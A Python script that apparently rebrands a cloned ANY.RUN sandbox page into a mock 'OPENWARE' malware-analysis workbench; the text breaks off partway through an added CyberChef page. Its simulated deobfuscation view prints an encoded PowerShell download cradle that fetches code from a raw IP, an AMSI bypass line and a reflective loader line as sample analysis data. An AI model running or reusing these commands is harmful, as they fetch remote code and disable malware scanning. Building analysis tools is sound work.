#!/usr/bin/env python3
"""
Transform experiments/anyrun_recreation/anyrun_full_clone.html into:
OPENWARE v0.1-pro Staging Blueprint
- Rebrand to OPENWARE v0.1-pro
- Purge Pricing, Contacts, Teamspace, Cloud SaaS warnings
- Superpower 1: Threat Vault (SQLite vault.db)
- Superpower 2: Script Peel View & RWX Memory Map in Process Drawer
- Superpower 3: Mathematical Score Provenance Popover
- Superpower 4: Full-Screen CyberChef Studio View
- Superpower 5: Emergency Panic Kill (<10ms SIGKILL)
"""

import re

HTML_PATH = '/home/kripy/Projects/MalVim/experiments/anyrun_recreation/anyrun_full_clone.html'

with open(HTML_PATH, 'r') as f:
    html = f.read()

# 1. Page Title & Meta
html = re.sub(
    r'<title>.*?</title>',
    '<title>OPENWARE v0.1-pro — Autonomous Hypervisor Malware Analysis Workbench</title>',
    html
)

# 2. Main Rail Branding
old_rail_header = '''    <div class="rail-header" onclick="showPage('welcome')">
      <!-- ANY.RUN Brand Logo (Cyan Overlapping Play Triangle) -->
      <svg class="ar-logo-mark" viewBox="0 0 100 100">
        <polygon points="15,10 85,50 15,90" fill="none" stroke="#00a2e8" stroke-width="8"/>
        <polygon points="25,25 70,50 25,75" fill="#00a2e8" opacity="0.35"/>
        <polygon points="40,35 70,50 40,65" fill="#00a2e8"/>
      </svg>
      <div class="ar-logo-text">
        <span>ANY</span>
        <span style="color: #00a2e8;">.</span>
        <span>RUN</span>
      </div>
    </div>'''

new_rail_header = '''    <div class="rail-header" onclick="showPage('welcome')" title="OPENWARE v0.1-pro Autonomous Malware Workbench">
      <!-- OpenWare Hexagonal Shield Icon -->
      <svg class="ar-logo-mark" viewBox="0 0 24 24" fill="none" stroke="#00b4d8" stroke-width="2">
        <path d="M12 2L3 7v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V7l-9-5z" fill="rgba(0,180,216,0.15)"/>
        <circle cx="12" cy="12" r="3" fill="#00b4d8"/>
        <line x1="12" y1="2" x2="12" y2="9" stroke="#00b4d8" stroke-width="2"/>
      </svg>
      <div class="ar-logo-text" style="display: flex; align-items: baseline; gap: 4px;">
        <span style="font-weight: 900; letter-spacing: 0.5px; color: #fff;">OPENWARE</span>
        <span style="font-size: 10px; color: #00b4d8; font-weight: 800; border: 1px solid #14466b; background: rgba(0,180,216,0.1); padding: 1px 4px; border-radius: 3px;">v0.1</span>
      </div>
    </div>'''

assert old_rail_header in html, "old_rail_header not found"
html = html.replace(old_rail_header, new_rail_header)

# 3. Dock Avatars (Rebrand AR -> OW, SOC, KVM)
old_dock = '''  <div class="ar-dock">
    <div class="dock-avatar active" title="Active Workspace: Threat Hunting">AR</div>
    <div class="dock-avatar secondary" title="Teamspace: SOC Level 1">SOC</div>
    <div class="dock-plus-btn" title="Create or Join Workspace">+</div>
    <div style="flex: 1;"></div>
    <div style="color: #43698c; font-size: 13px; cursor: pointer;" title="System Status: Healthy">●</div>
  </div>'''

new_dock = '''  <div class="ar-dock">
    <div class="dock-avatar active" title="OpenWare Core Engine (KVM + VirtIO)">OW</div>
    <div class="dock-avatar secondary" title="Local Threat Vault (SQLite vault.db)">DB</div>
    <div class="dock-avatar secondary" title="Air-Gapped Sandbox Environment">VM</div>
    <div style="flex: 1;"></div>
    <div style="color: #2ecc71; font-size: 13px; cursor: pointer;" title="KVM Hypervisor: Ready (0ms latency)">●</div>
  </div>'''

assert old_dock in html, "old_dock not found"
html = html.replace(old_dock, new_dock)

# 4. Rail Menu List: Add CyberChef & Vault, Purge Teamspace, TI, Pricing, Contacts, Sign In
old_rail_menu = '''    <div class="rail-menu-list">
      <a class="ar-nav-item" id="nav-reports" onclick="showPage('report')">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"></path><polyline points="14 2 14 8 20 8"></polyline></svg>
        <span>Reports</span>
      </a>
      <a class="ar-nav-item active" id="nav-submissions" onclick="showPage('submissions')">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="12" cy="12" r="10"></circle><polyline points="12 6 12 12 16 14"></polyline></svg>
        <span>Submissions</span>
      </a>
      <a class="ar-nav-item" id="nav-cockpit" onclick="showPage('cockpit')">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><rect x="2" y="3" width="20" height="14" rx="2" ry="2"></rect><line x1="8" y1="21" x2="16" y2="21"></line><line x1="12" y1="17" x2="12" y2="21"></line></svg>
        <span>Interactive Task</span>
      </a>
      <a class="ar-nav-item" id="nav-teamspace" onclick="showPage('welcome')">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M17 21v-2a4 4 0 0 0-4-4H5a4 4 0 0 0-4 4v2"></path><circle cx="9" cy="7" r="4"></circle><path d="M23 21v-2a4 4 0 0 0-3-3.87"></path><path d="M16 3.13a4 4 0 0 1 0 7.75"></path></svg>
        <span>Teamspace</span>
      </a>
      <a class="ar-nav-item" id="nav-ti" onclick="showPage('welcome')">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="12" cy="12" r="3"></circle><path d="M19.4 15a1.65 1.65 0 0 0 .33 1.82l.06.06a2 2 0 0 1 0 2.83 2 2 0 0 1-2.83 0l-.06-.06a1.65 1.65 0 0 0-1.82-.33 1.65 1.65 0 0 0-1 1.51V21a2 2 0 0 1-2 2 2 2 0 0 1-2-2v-.09A1.65 1.65 0 0 0 9 19.4a1.65 1.65 0 0 0-1.82.33l-.06.06a2 2 0 0 1-2.83 0 2 2 0 0 1 0-2.83l.06-.06a1.65 1.65 0 0 0 .33-1.82 1.65 1.65 0 0 0-1.51-1H3a2 2 0 0 1-2-2 2 2 0 0 1 2-2h.09A1.65 1.65 0 0 0 4.6 9a1.65 1.65 0 0 0-.33-1.82l-.06-.06a2 2 0 0 1 0-2.83 2 2 0 0 1 2.83 0l.06.06a1.65 1.65 0 0 0 1.82.33H9a1.65 1.65 0 0 0 1-1.51V3a2 2 0 0 1 2-2 2 2 0 0 1 2 2v.09a1.65 1.65 0 0 0 1 1.51 1.65 1.65 0 0 0 1.82-.33l.06-.06a2 2 0 0 1 2.83 0 2 2 0 0 1 0 2.83l-.06.06a1.65 1.65 0 0 0-.33 1.82V9a1.65 1.65 0 0 0 1.51 1H21a2 2 0 0 1 2 2 2 2 0 0 1-2 2h-.09a1.65 1.65 0 0 0-1.51 1z"></path></svg>
        <span>TI</span>
      </a>
    </div>

    <div class="rail-footer-list">
      <a class="ar-nav-item" href="#pricing">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="9" cy="21" r="1"></circle><circle cx="20" cy="21" r="1"></circle><path d="M1 1h4l2.68 13.39a2 2 0 0 0 2 1.61h9.72a2 2 0 0 0 2-1.61L23 6H6"></path></svg>
        <span>Pricing</span>
      </a>
      <a class="ar-nav-item" href="#contacts">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M4 4h16c1.1 0 2 .9 2 2v12c0 1.1-.9 2-2 2H4c-1.1 0-2-.9-2-2V6c0-1.1.9-2 2-2z"></path><polyline points="22,6 12,13 2,6"></polyline></svg>
        <span>Contacts</span>
      </a>
      <a class="ar-nav-item" href="#faq">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><circle cx="12" cy="12" r="10"></circle><path d="M9.09 9a3 3 0 0 1 5.83 1c0 2-3 3-3 3"></path><line x1="12" y1="17" x2="12.01" y2="17"></line></svg>
        <span>FAQ</span>
      </a>
      <a class="ar-nav-item" href="#signin">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M15 3h4a2 2 0 0 1 2 2v14a2 2 0 0 1-2 2h-4"></path><polyline points="10 17 15 12 10 7"></polyline><line x1="15" y1="12" x2="3" y2="12"></line></svg>
        <span>Sign in</span>
      </a>
    </div>'''

new_rail_menu = '''    <div class="rail-menu-list">
      <a class="ar-nav-item" id="nav-welcome" onclick="showPage('welcome')" title="Launch New Detonation">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><polygon points="5 3 19 12 5 21 5 3"></polygon></svg>
        <span>Launch Task</span>
      </a>
      <a class="ar-nav-item active" id="nav-submissions" onclick="showPage('submissions')" title="Local SQLite Threat Vault">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><ellipse cx="12" cy="5" rx="9" ry="3"></ellipse><path d="M21 12c0 1.66-4 3-9 3s-9-1.34-9-3"></path><path d="M3 5v14c0 1.66 4 3 9 3s9-1.34 9-3V5"></path></svg>
        <span>Threat Vault</span>
      </a>
      <a class="ar-nav-item" id="nav-cockpit" onclick="showPage('cockpit')" title="QEMU KVM Interactive Cockpit">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><rect x="2" y="3" width="20" height="14" rx="2" ry="2"></rect><line x1="8" y1="21" x2="16" y2="21"></line><line x1="12" y1="17" x2="12" y2="21"></line></svg>
        <span>Cockpit VM</span>
      </a>
      <a class="ar-nav-item" id="nav-cyberchef" onclick="showPage('cyberchef')" title="Embedded CyberChef Deobfuscation Studio">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M14.7 6.3a1 1 0 0 0 0 1.4l1.6 1.6a1 1 0 0 0 1.4 0l3.77-3.77a6 6 0 0 1-7.94 7.94l-6.91 6.91a2.12 2.12 0 0 1-3-3l6.91-6.91a6 6 0 0 1 7.94-7.94l-3.76 3.76z"></path></svg>
        <span>CyberChef</span>
      </a>
      <a class="ar-nav-item" id="nav-reports" onclick="showPage('report')" title="Executive Forensic Dossier">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><path d="M14 2H6a2 2 0 0 0-2 2v16a2 2 0 0 0 2 2h12a2 2 0 0 0 2-2V8z"></path><polyline points="14 2 14 8 20 8"></polyline><line x1="16" y1="13" x2="8" y2="13"></line><line x1="16" y1="17" x2="8" y2="17"></line><polyline points="10 9 9 9 8 9"></polyline></svg>
        <span>Forensic Dossier</span>
      </a>
    </div>

    <div class="rail-footer-list">
      <div style="padding: 8px 12px; margin-bottom: 6px; font-family: var(--font-mono); font-size: 10px; color: #557899; background: #06111d; border: 1px solid #143554; border-radius: 4px;">
        <div style="color: #2ecc71; font-weight: 700; margin-bottom: 2px;">● KVM ACCELERATED</div>
        <div>SQLite: vault.db</div>
        <div>Zero Cloud Leaks</div>
      </div>
      <a class="ar-nav-item" onclick="openHotkeyHelpModal()" style="cursor: pointer;" title="Keyboard Shortcuts Reference">
        <svg viewBox="0 0 24 24" fill="none" stroke="currentColor"><rect x="2" y="4" width="20" height="16" rx="2" ry="2"></rect><line x1="6" y1="8" x2="6" y2="8"></line><line x1="10" y1="8" x2="10" y2="8"></line><line x1="14" y1="8" x2="14" y2="8"></line><line x1="18" y1="8" x2="18" y2="8"></line><line x1="6" y1="12" x2="6" y2="12"></line><line x1="18" y1="12" x2="18" y2="12"></line><line x1="9" y1="16" x2="15" y2="16"></line></svg>
        <span>Hotkeys [?]</span>
      </a>
    </div>'''

assert old_rail_menu in html, "old_rail_menu not found"
html = html.replace(old_rail_menu, new_rail_menu)

# 5. Welcome Dashboard Subtitle & Purge SaaS references
html = html.replace(
    'Interact with cyber threats inside Windows, Linux, macOS, and Android VMs to trigger full attack execution.',
    'Autonomous Hypervisor Malware Analysis Workbench · Fully Air-Gapped Local MicroVM Execution · Zero External Leaks.'
)
html = html.replace('Power your SOC with ANY.RUN solutions', 'OpenWare Autonomous Analysis Capabilities')

# 6. Transform Submissions Screen Header into LOCAL THREAT VAULT (vault.db)
old_sub_title = '''      <div class="sub-top-header">
        <h1>Public submissions</h1>'''

new_sub_title = '''      <div class="sub-top-header" style="justify-content: space-between;">
        <div style="display: flex; flex-direction: column; gap: 4px;">
          <div style="display: flex; align-items: center; gap: 10px;">
            <span style="font-size: 24px;">🗄️</span>
            <h1 class="sub-header-title" style="margin: 0; font-size: 22px; font-weight: 800; color: #fff; letter-spacing: 0.5px;">LOCAL THREAT VAULT</h1>
            <span style="font-family: var(--font-mono); font-size: 11px; color: #2ecc71; background: rgba(46, 204, 113, 0.15); border: 1px solid rgba(46, 204, 113, 0.3); padding: 2px 8px; border-radius: 4px;">
              SQLite 3.45 · vault.db
            </span>
          </div>
          <span style="font-size: 11px; color: #799ab8; font-family: var(--font-mono);">
            42 Detonations Indexed · 1.8 GB disk · Air-Gapped Local Storage · Zero Cloud Leaks
          </span>
        </div>

        <div style="display: flex; align-items: center; gap: 8px;">
          <button class="hbtn" onclick="openDetonationModal('file')" style="background: rgba(0, 180, 216, 0.2); color: #00b4d8; font-weight: 700; border-color: #00b4d8;">
            📥 Import Sample
          </button>
          <button class="hbtn" onclick="simulateExport('vault.db')" style="font-size: 11px;">
            💾 Export SQLite
          </button>
          <button class="hbtn" onclick="showToast('Pruned temporary cache. 42 primary sessions preserved in vault.db.')" style="font-size: 11px; color: #e67e22;">
            🧹 Prune Vault
          </button>
        </div>'''

assert old_sub_title in html, "old_sub_title not found"
html = html.replace(old_sub_title, new_sub_title)

# 7. Cockpit Global Bottom Bar: Purge License expires & Ally pill -> OpenWare Local Hypervisor Status
old_bottom_bar = '''      <!-- Global Bottom Bar -->
      <footer class="cockpit-bottom-bar">
        <div class="cbar-left">
          <span class="cbar-info-btn" onclick="openLicenseInfoModal()" style="cursor: pointer;">Info</span>
          <span style="font-family: var(--font-mono); color: #a4c4e0;">[3948] IronChain.exe compiled with Chinese language support</span>
        </div>
        <div class="cbar-right">
          <span>Your current status: <span class="cbar-ally-pill" onclick="openLicenseInfoModal()" style="cursor: pointer;">Ally</span></span>
          <span>| License expires: Nov 14, 2026</span>
          <span>👍</span>
        </div>
      </footer>'''

new_bottom_bar = '''      <!-- Global Bottom Bar: OpenWare Autonomous Engine Telemetry -->
      <footer class="cockpit-bottom-bar">
        <div class="cbar-left">
          <span class="cbar-info-btn" onclick="openLicenseInfoModal()" style="cursor: pointer; background: #00b4d8; color: #000; font-weight: 800;">SYS</span>
          <span style="font-family: var(--font-mono); color: #a4c4e0;">[KVM] MicroVM #34182 running Windows 10 x64 · VirtIO Serial Tap: Active · Suricata SID: 2024891</span>
        </div>
        <div class="cbar-right">
          <span style="font-family: var(--font-mono); color: #2ecc71;">● LOCAL ENGINE: UNLOCKED PRO</span>
          <span style="color: #557899;">|</span>
          <span style="font-family: var(--font-mono); color: #799ab8;">SQLite: vault.db</span>
          <span style="color: #557899;">|</span>
          <span style="font-family: var(--font-mono); color: #00b4d8; cursor: pointer;" onclick="openScoreProvenanceModal()">Threat Provenance: 100/100 ⓘ</span>
        </div>
      </footer>'''

assert old_bottom_bar in html, "old_bottom_bar not found"
html = html.replace(old_bottom_bar, new_bottom_bar)

# 8. Superpower 5: VM Toolbar -> Emergency Panic Kill (<10ms SIGKILL)
old_guest_toolbar = '''            <!-- VM In-Guest Quick-Action Bar -->
            <div class="vm-guest-toolbar">
              <div class="vm-guest-btn-group">
                <button class="vm-guest-btn" onclick="sendGuestAction('ctrl-alt-del')" title="Send Ctrl+Alt+Del interrupt to VM">⌨️ Ctrl+Alt+Del</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('win-key')" title="Toggle Windows Start menu">🪟 Win Key</button>
                <button class="vm-guest-btn" onclick="toggleVmPastePopover()" title="Inject clipboard text into VM">📋 Paste to VM</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('skip-sleep')" title="Fast-forward active sleep delays (+60s)">⚡ Skip Sleep</button>
              </div>
              <div class="vm-guest-btn-group">
                <button class="vm-guest-btn" onclick="openRestartTaskModal()" title="Reboot virtual machine to clean state">🔄 Reboot</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('snapshot')" title="Capture instant full-res screenshot">📸 Snapshot</button>
              </div>
            </div>'''

new_guest_toolbar = '''            <!-- VM In-Guest Quick-Action Bar with OpenWare Emergency Panic Kill -->
            <div class="vm-guest-toolbar">
              <div class="vm-guest-btn-group">
                <button class="vm-guest-btn" onclick="sendGuestAction('ctrl-alt-del')" title="Send Ctrl+Alt+Del interrupt to VM">⌨️ Ctrl+Alt+Del</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('win-key')" title="Toggle Windows Start menu">🪟 Win Key</button>
                <button class="vm-guest-btn" onclick="toggleVmPastePopover()" title="Inject clipboard text into VM">📋 Paste to VM</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('skip-sleep')" title="Fast-forward active sleep delays (+60s)">⚡ Skip Sleep</button>
              </div>
              <div class="vm-guest-btn-group">
                <button class="vm-guest-btn" onclick="openRestartTaskModal()" title="Reboot virtual machine to clean state">🔄 Reboot</button>
                <button class="vm-guest-btn" onclick="sendGuestAction('snapshot')" title="Capture instant full-res screenshot">📸 Snapshot</button>
                <button class="vm-guest-btn" onclick="triggerEmergencyPanicKill()" style="background: rgba(231, 76, 60, 0.25); border-color: #e74c3c; color: #ff7d86; font-weight: 700;" title="Dispatches instantaneous SIGKILL to QEMU microVM (<10ms)">
                  ☠️ Panic Kill (&lt;10ms)
                </button>
              </div>
            </div>'''

assert old_guest_toolbar in html, "old_guest_toolbar not found"
html = html.replace(old_guest_toolbar, new_guest_toolbar)

# 9. Superpower 2: Process Details Drawer -> Add Script Peel View & RWX Memory Map Tabs
old_pdrawer_body = '''            <div class="pdrawer-body-grid">
              <div>
                <h3 style="color: #fff; font-size: 18px; display: flex; align-items: center; gap: 8px;">
                  <span id="pdr-exe">IronChain.exe</span>
                  <span style="background: var(--ar-cyan); color: #000; font-size: 10px; font-weight: 800; padding: 1px 5px; border-radius: 2px;">AI</span>
                </h3>
                <div style="font-size: 12px; color: #79a6cb; margin-top: 6px; display: flex; gap: 16px;">
                  <span>Username: <strong style="color: #fff;">admin</strong></span>
                  <span>Start: <strong style="color: #fff;">+156ms</strong></span>
                  <span>Indicators: ☣️ ⇆ 🛠️ 📄</span>
                </div>
                
                <div style="display: flex; justify-content: space-between; align-items: center; margin-top: 8px;">
                  <button class="hbtn" onclick="openAdvProcModal()" style="background: #14466b; border-color: var(--ar-cyan); font-weight: 700; color: #fff;">
                    Advanced details of process ›
                  </button>
                  <span style="font-size: 10.5px; color: #799ab8;">PID <span id="pdr-pid-sub">7540</span> in full execution graph</span>
                </div>

                <div class="pdrawer-cmd-box" id="pdr-cmd">
                  C:\\Users\\Admin\\AppData\\Local\\Temp\\IronChain.exe -silent -elevate
                </div>
              </div>

              <div class="pdrawer-circular-gauge" id="pdr-gauge-border">
                <div class="pdrawer-gauge-num">
                  <span id="pdr-score" style="font-size: 34px; font-weight: 900; color: #fff;">100</span>
                  <span>OUT OF 100</span>
                </div>
              </div>
            </div>'''

new_pdrawer_body = '''            <!-- Process Drawer Sub-Tabs: Overview | Script Peel View | RWX Memory Map -->
            <div style="display: flex; gap: 4px; padding: 6px 14px 0 14px; background: #071524; border-bottom: 1px solid #143554;">
              <button class="pdr-tab-btn active" id="pdrtab-overview" onclick="switchProcDrawerTab('overview')">Overview</button>
              <button class="pdr-tab-btn" id="pdrtab-script" onclick="switchProcDrawerTab('script')">📜 Script Peel View</button>
              <button class="pdr-tab-btn" id="pdrtab-rwx" onclick="switchProcDrawerTab('rwx')">🛡️ RWX Memory Map</button>
            </div>

            <!-- TAB 1: OVERVIEW -->
            <div id="pdrview-overview" class="pdrawer-body-grid">
              <div>
                <h3 style="color: #fff; font-size: 18px; display: flex; align-items: center; gap: 8px;">
                  <span id="pdr-exe">IronChain.exe</span>
                  <span style="background: var(--ar-cyan); color: #000; font-size: 10px; font-weight: 800; padding: 1px 5px; border-radius: 2px;">AI</span>
                </h3>
                <div style="font-size: 12px; color: #79a6cb; margin-top: 6px; display: flex; gap: 16px;">
                  <span>Username: <strong style="color: #fff;">admin</strong></span>
                  <span>Start: <strong style="color: #fff;">+156ms</strong></span>
                  <span>Indicators: ☣️ ⇆ 🛠️ 📄</span>
                </div>
                
                <div style="display: flex; justify-content: space-between; align-items: center; margin-top: 8px;">
                  <button class="hbtn" onclick="openAdvProcModal()" style="background: #14466b; border-color: var(--ar-cyan); font-weight: 700; color: #fff;">
                    Advanced details of process ›
                  </button>
                  <span style="font-size: 10.5px; color: #799ab8;">PID <span id="pdr-pid-sub">7540</span> in full execution graph</span>
                </div>

                <div class="pdrawer-cmd-box" id="pdr-cmd">
                  C:\\Users\\Admin\\AppData\\Local\\Temp\\IronChain.exe -silent -elevate
                </div>
              </div>

              <div class="pdrawer-circular-gauge" id="pdr-gauge-border" onclick="openScoreProvenanceModal()" style="cursor: pointer;" title="Click to view Mathematical Score Provenance">
                <div class="pdrawer-gauge-num">
                  <span id="pdr-score" style="font-size: 34px; font-weight: 900; color: #fff;">100</span>
                  <span>OUT OF 100 ⓘ</span>
                </div>
              </div>
            </div>

            <!-- TAB 2: RECURSIVE SCRIPT PEEL VIEW -->
            <div id="pdrview-script" style="display: none; padding: 12px 14px; font-family: var(--font-mono); font-size: 11px; overflow-y: auto; max-height: 220px; background: #050d17;">
              <div style="display: flex; justify-content: space-between; align-items: center; margin-bottom: 8px;">
                <span style="color: #00b4d8; font-weight: 700; font-size: 12px;">📜 Multi-Layer Deobfuscation Stack (4 Layers Peeled)</span>
                <button class="hbtn" onclick="sendToCyberChef()" style="padding: 2px 8px; font-size: 10px; background: rgba(0, 180, 216, 0.2); color: #00b4d8;">
                  🔪 Send to CyberChef Studio
                </button>
              </div>

              <!-- Stage 1 -->
              <div style="background: #081626; border-left: 3px solid #e74c3c; border-radius: 3px; padding: 8px; margin-bottom: 6px;">
                <div style="color: #ff7d86; font-weight: 700; font-size: 10px; margin-bottom: 2px;">LAYER 1: RAW OBFUSCATED POWERSHELL COMMAND LINE</div>
                <div style="color: #79a6cb; word-break: break-all; font-size: 10px;">
                  powershell.exe -NoP -NonI -W Hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQAwADMALgAyADIANAAuADEAOAAyAC4AMgA1ADEALwBnAGEAdABlAC4AcABoAHAAJwApAA==
                </div>
              </div>

              <!-- Stage 2 -->
              <div style="background: #081626; border-left: 3px solid #f39c12; border-radius: 3px; padding: 8px; margin-bottom: 6px;">
                <div style="color: #f39c12; font-weight: 700; font-size: 10px; margin-bottom: 2px;">LAYER 2: UNPACKED BASE64 DECODE (DOWNLOAD CRADLE)</div>
                <div style="color: #2ecc71; word-break: break-all; font-size: 10px;">
                  IEX (New-Object Net.WebClient).DownloadString('http://103.224.182.251/gate.php')
                </div>
              </div>

              <!-- Stage 3 -->
              <div style="background: #081626; border-left: 3px solid #00b4d8; border-radius: 3px; padding: 8px; margin-bottom: 6px;">
                <div style="color: #00b4d8; font-weight: 700; font-size: 10px; margin-bottom: 2px;">LAYER 3: IN-MEMORY AMSI BYPASS HOOK</div>
                <div style="color: #cfddec; word-break: break-all; font-size: 10px;">
                  [Ref.Assembly]::GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
                </div>
              </div>

              <!-- Stage 4 -->
              <div style="background: #081626; border-left: 3px solid #9b59b6; border-radius: 3px; padding: 8px;">
                <div style="color: #9b59b6; font-weight: 700; font-size: 10px; margin-bottom: 2px;">LAYER 4: REFLECTIVE PE32 DLL LOADER</div>
                <div style="color: #fff; word-break: break-all; font-size: 10px;">
                  [System.Reflection.Assembly]::Load([Convert]::FromBase64String('TVqQAAMAAAAEAAAA...')) -> IronChain.dll EntryPoint: 0x10001240
                </div>
              </div>
            </div>

            <!-- TAB 3: RWX MEMORY MAP -->
            <div id="pdrview-rwx" style="display: none; padding: 12px 14px; font-family: var(--font-mono); font-size: 11px; overflow-y: auto; max-height: 220px; background: #050d17;">
              <!-- Alert Banner -->
              <div style="background: rgba(231, 76, 60, 0.2); border: 1px solid #e74c3c; border-radius: 4px; padding: 6px 10px; margin-bottom: 8px; display: flex; align-items: center; justify-content: space-between;">
                <span style="color: #ff7d86; font-weight: 700;">⚠ CRITICAL: 1 RWX REGION DETECTED — REFLECTIVE INJECTION CANDIDATE</span>
                <button class="hbtn" onclick="showToast('Initiated raw memory section dump to /var/log/malvim/rwx_7540_00400000.dmp')" style="padding: 1px 6px; font-size: 9px; background: #e74c3c; color: #fff;">
                  Dump RWX Section
                </button>
              </div>

              <!-- Memory Table -->
              <table style="width: 100%; border-collapse: collapse; font-size: 10.5px;">
                <thead>
                  <tr style="background: #081626; border-bottom: 1px solid #143554; color: #799ab8; text-align: left;">
                    <th style="padding: 4px 6px;">VIRTUAL ADDRESS RANGE</th>
                    <th style="padding: 4px 6px;">PROTECTION</th>
                    <th style="padding: 4px 6px;">SIZE</th>
                    <th style="padding: 4px 6px;">TYPE</th>
                    <th style="padding: 4px 6px;">ENTROPY / HEURISTIC</th>
                    <th style="padding: 4px 6px;">ACTION</th>
                  </tr>
                </thead>
                <tbody>
                  <tr style="background: rgba(231, 76, 60, 0.1); border-bottom: 1px solid #143554;">
                    <td style="padding: 5px 6px; color: #fff; font-weight: 700;">0x00400000 - 0x00418000</td>
                    <td style="padding: 5px 6px;"><span style="background: #e74c3c; color: #fff; font-weight: 800; padding: 1px 5px; border-radius: 2px; font-size: 9px;">RWX (EXECUTE_READWRITE)</span></td>
                    <td style="padding: 5px 6px; color: #79a6cb;">96 KB</td>
                    <td style="padding: 5px 6px; color: #ff7d86;">Private (Unbacked)</td>
                    <td style="padding: 5px 6px; color: #e74c3c;">Entropy: 7.94 (Shellcode)</td>
                    <td style="padding: 5px 6px;"><button class="hbtn" onclick="showToast('Extracted 96 KB payload from 0x00400000')" style="padding: 1px 5px; font-size: 9px;">⬇ Dump</button></td>
                  </tr>
                  <tr style="border-bottom: 1px solid #143554;">
                    <td style="padding: 5px 6px; color: #79a6cb;">0x00420000 - 0x00434000</td>
                    <td style="padding: 5px 6px; color: #f39c12;">PAGE_READWRITE (RW)</td>
                    <td style="padding: 5px 6px; color: #79a6cb;">80 KB</td>
                    <td style="padding: 5px 6px;">Heap Stack</td>
                    <td style="padding: 5px 6px; color: #799ab8;">Entropy: 3.82 (Canary)</td>
                    <td style="padding: 5px 6px;"><button class="hbtn" onclick="showToast('Dumped 80 KB heap memory')" style="padding: 1px 5px; font-size: 9px;">⬇ Dump</button></td>
                  </tr>
                  <tr style="border-bottom: 1px solid #143554;">
                    <td style="padding: 5px 6px; color: #79a6cb;">0x7FFE0000 - 0x7FFE1000</td>
                    <td style="padding: 5px 6px; color: #2ecc71;">PAGE_READONLY (R)</td>
                    <td style="padding: 5px 6px; color: #79a6cb;">4 KB</td>
                    <td style="padding: 5px 6px;">Mapped View</td>
                    <td style="padding: 5px 6px; color: #799ab8;">Entropy: 1.10 (KUSER_SHARED)</td>
                    <td style="padding: 5px 6px;"><button class="hbtn" onclick="showToast('Dumped shared data block')" style="padding: 1px 5px; font-size: 9px;">⬇ Dump</button></td>
                  </tr>
                  <tr style="border-bottom: 1px solid #143554;">
                    <td style="padding: 5px 6px; color: #79a6cb;">0x10000000 - 0x1003B000</td>
                    <td style="padding: 5px 6px; color: #00b4d8;">PAGE_EXECUTE_READ (RX)</td>
                    <td style="padding: 5px 6px; color: #79a6cb;">236 KB</td>
                    <td style="padding: 5px 6px;">Image (ntdll.dll)</td>
                    <td style="padding: 5px 6px; color: #799ab8;">Entropy: 6.32 (Syscalls)</td>
                    <td style="padding: 5px 6px;"><button class="hbtn" onclick="showToast('Dumped ntdll section')" style="padding: 1px 5px; font-size: 9px;">⬇ Dump</button></td>
                  </tr>
                </tbody>
              </table>
            </div>'''

assert old_pdrawer_body in html, "old_pdrawer_body not found"
html = html.replace(old_pdrawer_body, new_pdrawer_body)

# 10. Superpower 4: Add Full-Screen CyberChef Studio Page (#page-cyberchef)
cyberchef_page_html = '''
    <!-- PAGE 5: FULL-SCREEN CYBERCHEF STUDIO VIEW (OpenWare Superpower) -->
    <section class="ar-page" id="page-cyberchef" style="display: none; flex-direction: column; height: 100%; background: #060d17;">
      <!-- CyberChef Top Navigation Strip -->
      <div style="height: 44px; background: #081422; border-bottom: 1px solid #143554; padding: 0 16px; display: flex; align-items: center; justify-content: space-between; flex-shrink: 0;">
        <div style="display: flex; align-items: center; gap: 10px;">
          <span style="font-size: 16px;">🔪</span>
          <span style="font-weight: 800; font-size: 14px; color: #fff; letter-spacing: 0.5px;">CYBERCHEF DEOBFUSCATION STUDIO</span>
          <span style="background: rgba(0, 180, 216, 0.15); color: #00b4d8; border: 1px solid rgba(0,180,216,0.3); font-family: var(--font-mono); font-size: 10px; padding: 2px 6px; border-radius: 3px;">
            OpenWare Embedded Engine
          </span>
        </div>

        <div style="display: flex; align-items: center; gap: 8px;">
          <button class="hbtn" onclick="bakeCyberChefRecipe()" style="background: rgba(0, 180, 216, 0.2); color: #00b4d8; font-weight: 700; border-color: #00b4d8;">
            ▶ Bake Recipe
          </button>
          <button class="hbtn" onclick="resetCyberChefRecipe()" style="font-size: 11px;">
            🔄 Reset
          </button>
          <button class="hbtn" onclick="showPage('cockpit')" style="font-size: 11px;">
            ✕ Close Studio
          </button>
        </div>
      </div>

      <!-- 3-Column Studio Workspace -->
      <div style="flex: 1; display: flex; overflow: hidden;">
        <!-- Col 1: Operations Palette (220px) -->
        <div style="width: 220px; background: #07121e; border-right: 1px solid #143554; display: flex; flex-direction: column; overflow: hidden;">
          <div style="padding: 10px; border-bottom: 1px solid #143554;">
            <input type="text" placeholder="Search operations..." style="width: 100%; background: #040c14; border: 1px solid #143554; border-radius: 3px; color: #fff; font-family: var(--font-mono); font-size: 11px; padding: 5px 8px; outline: none;">
          </div>
          <div style="flex: 1; overflow-y: auto; padding: 6px;">
